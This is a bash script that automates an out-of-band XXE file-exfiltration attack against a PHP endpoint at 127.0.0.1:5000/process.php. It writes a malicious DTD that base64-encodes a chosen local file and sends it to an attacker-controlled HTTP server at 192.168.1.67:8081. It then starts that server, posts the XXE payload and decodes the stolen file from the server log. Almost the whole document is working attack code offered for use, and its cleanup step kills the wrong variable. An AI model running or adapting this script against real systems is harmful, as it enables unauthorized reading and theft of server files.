#!/usr/bin/env bash

#Colours
greenColour="\e[0;32m\033[1m"
endColour="\033[0m\e[0m"
redColour="\e[0;31m\033[1m"
blueColour="\e[0;34m\033[1m"
yellowColour="\e[0;33m\033[1m"
purpleColour="\e[0;35m\033[1m"
turquoiseColour="\e[0;36m\033[1m"
grayColour="\e[0;37m\033[1m"

function printing_help(){
  echo -e "\n\t${greenColour}[?] -------------------- Help Pannel -------------------- [?]${endColour}"
  echo -e "\n\t\t${yellowColour}[+] ${turquoiseColour}-f${endColour}${yellowColour} Write the full path of a file${endColour}"
  echo -e "\t\t${yellowColour}[+] ${turquoiseColour}-h${endColour}${yellowColour} Print Help${endColour}"
}
# strings traffic.log | grep -oP "file=\K.*" | awk '{print $1}' | base64 -d
function xxe_request(){
  file_name=$1
  echo -e "\n\t${greenColour}[?] -------------------- Staring XXE Pannel -------------------- [?]${endColour}"
  echo -e "\n\t\t${yellowColour}[+] Making Entity Request with the file ${endColour}${turquoiseColour}$file_name${endColour}"
  malicious_dtd="""
<!ENTITY % file SYSTEM \"php://filter/convert.base64-encode/resource=$file_name\"> <!ENTITY % eval \"<!ENTITY &#x25; exfil SYSTEM 'http://192.168.1.67:8081/?file=%file;'>\"> %eval; %exfil;"""
  echo $malicious_dtd > malicious.dtd
  echo -e "\n\t\t${grayColour}[+] Starting Server${endColour}"
  echo -e "\t\t${grayColour}[+] Sending server traffic to traffic.log${endColour}"
  python -m http.server 8081 2>traffic.log &
  PDI=$!
  sleep 1
  echo -e "\n\t\t${blueColour}[+] Sending Data to server${endColour}"
  curl -s -X POST "http://127.0.0.1:5000/process.php" -d '<?xml version="1.0" encoding="UTF-8"?>

<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://192.168.1.67:8081/malicious.dtd"> %xxe;]>

<root><name>test</name><tel>1234567890</tel><email>

pedro

</email><password>test</password></root>' &>/dev/null
  echo -e "\n\t\t${purpleColour}[+] Extracting Data${endColour}"
  strings traffic.log | grep -oP "file=\K.*" | awk '{print $1}' | base64 -d > extracted_data
  clear
  echo -e "\n\t\t${greenColour}[+] Data Extracted${endColour}"
  cat extracted_data | bat 
  kill -9 $PID 2>/dev/null
  wait $PID 2>/dev/null
}

declare -i counter=0
while getopts "f:h" arg; do
  case $arg in
    f) file=$OPTARG; let counter+=2;;
    h);;
  esac
done

if [ $counter -eq 2 ]; then
  xxe_request $file
else
  printing_help
fi
